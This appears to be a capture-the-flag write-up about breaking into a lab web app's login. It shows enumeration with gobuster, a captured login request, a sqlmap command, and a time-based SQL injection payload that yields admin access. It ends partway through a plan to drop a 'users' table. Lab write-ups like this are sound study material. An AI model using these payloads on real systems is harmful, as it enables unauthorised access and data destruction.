#Given a website 

<img width="1865" height="956" alt="image" src="https://github.com/user-attachments/assets/cbb6c14a-5187-47fd-ad7b-faba5f884256" />




###Intuation: page source
First I check the page source: 


<img width="895" height="436" alt="image" src="https://github.com/user-attachments/assets/bb5b3019-96e1-4bdc-895a-84e80ee93101" />

This says: go to mail.log 

so we go /mail.log 


##### /mail.log
<img width="902" height="988" alt="image" src="https://github.com/user-attachments/assets/e5d1be79-1261-4e5f-9fc9-d635389766e2" />


After reading mail.log I understood that inorder to login as admin we must delete the current table, and then the given credentials
will be valid to use 

But it wont hurt to test the given credentials: They didnt work!

# Step 1: gobuster 
<img width="993" height="886" alt="image" src="https://github.com/user-attachments/assets/55997329-2d8b-4bf0-80f8-1439b967b5f1" />



now I know basiclly all the paths on the site 

exploring: script.js 

<img width="985" height="917" alt="image" src="https://github.com/user-attachments/assets/81263535-1906-4bb5-a8f6-23653acb90a2" />



We see that in the login form there are filters only on the username field, meaning that the password is vulnrabile.

The filters are: ```['or', 'and', 'union', 'select', '"', "'"]```



# Step 2: sqlmap 

First we open burp suite and see the request when we try to login with dummy values:

<img width="985" height="917" alt="image" src="https://github.com/user-attachments/assets/02749a56-7d9d-4403-a3aa-136832ed9ae4" />



* Now we want to take the request and send it to sqlmap to check for injections for me

```
POST /functions.php HTTP/1.1
Host: 10.114.175.92
Content-Length: 42
X-Requested-With: XMLHttpRequest
Accept-Language: en-US,en;q=0.9
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36
Origin: http://10.114.175.92
Referer: http://10.114.175.92/login.php
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f1hr8kn11fjsu686pm0ha472vg
Connection: keep-alive

username=test&password=test&function=login
```

<img width="803" height="558" alt="image" src="https://github.com/user-attachments/assets/74a8ed09-32f6-454a-a367-07028511375d" />



run the sqlmap with the command: ```sqlmap -r req.txt --level=3 --risk=3```

Found the vunrability:
<img width="1106" height="474" alt="image" src="https://github.com/user-attachments/assets/e315250b-24ec-4bca-af2d-a34245cf1c27" />


The vurnrablity is times based: 
```Payload: username=test' RLIKE SLEEP(5)-- loQg&password=test&function=login```

Executing:
<img width="1569" height="506" alt="image" src="https://github.com/user-attachments/assets/1f56d989-2516-4ffd-91b7-ac613bd7f7c3" />

Response: 
```
{"status":"success","message":"Login successful","is_admin":"true","first_name":"dev","last_name":"dev","redirect_link":"dashboard.php?isadmin=false"}
```

<img width="1846" height="766" alt="image" src="https://github.com/user-attachments/assets/7cee8169-2f93-4f03-91e5-24fdf41d82ba" />



We are in!!!


# Step 2: delete 'users' table - name was given in the mail.log
img 1
<img width="1855" height="637" alt="image" src="https://github.com/user-attachments/assets/888224d9-80ca-4261-8e79-0492210781f9" />

img 2
<img width="1855" height="637" alt="image" src="https://github.com/user-attachments/assets/d83d56c6-9510-43ca-b097-0750f62a8da1" />

## Intuation: 
According to img1 we can see that there is a table called leadeboard that contains all these diffrent scores
and according to img2 we cant edit the table, so maybe the 'users' table and 'leaderboard' table are on the same db, that way we can delete the 'users' through simple SQLI.

1) Test the edit fields




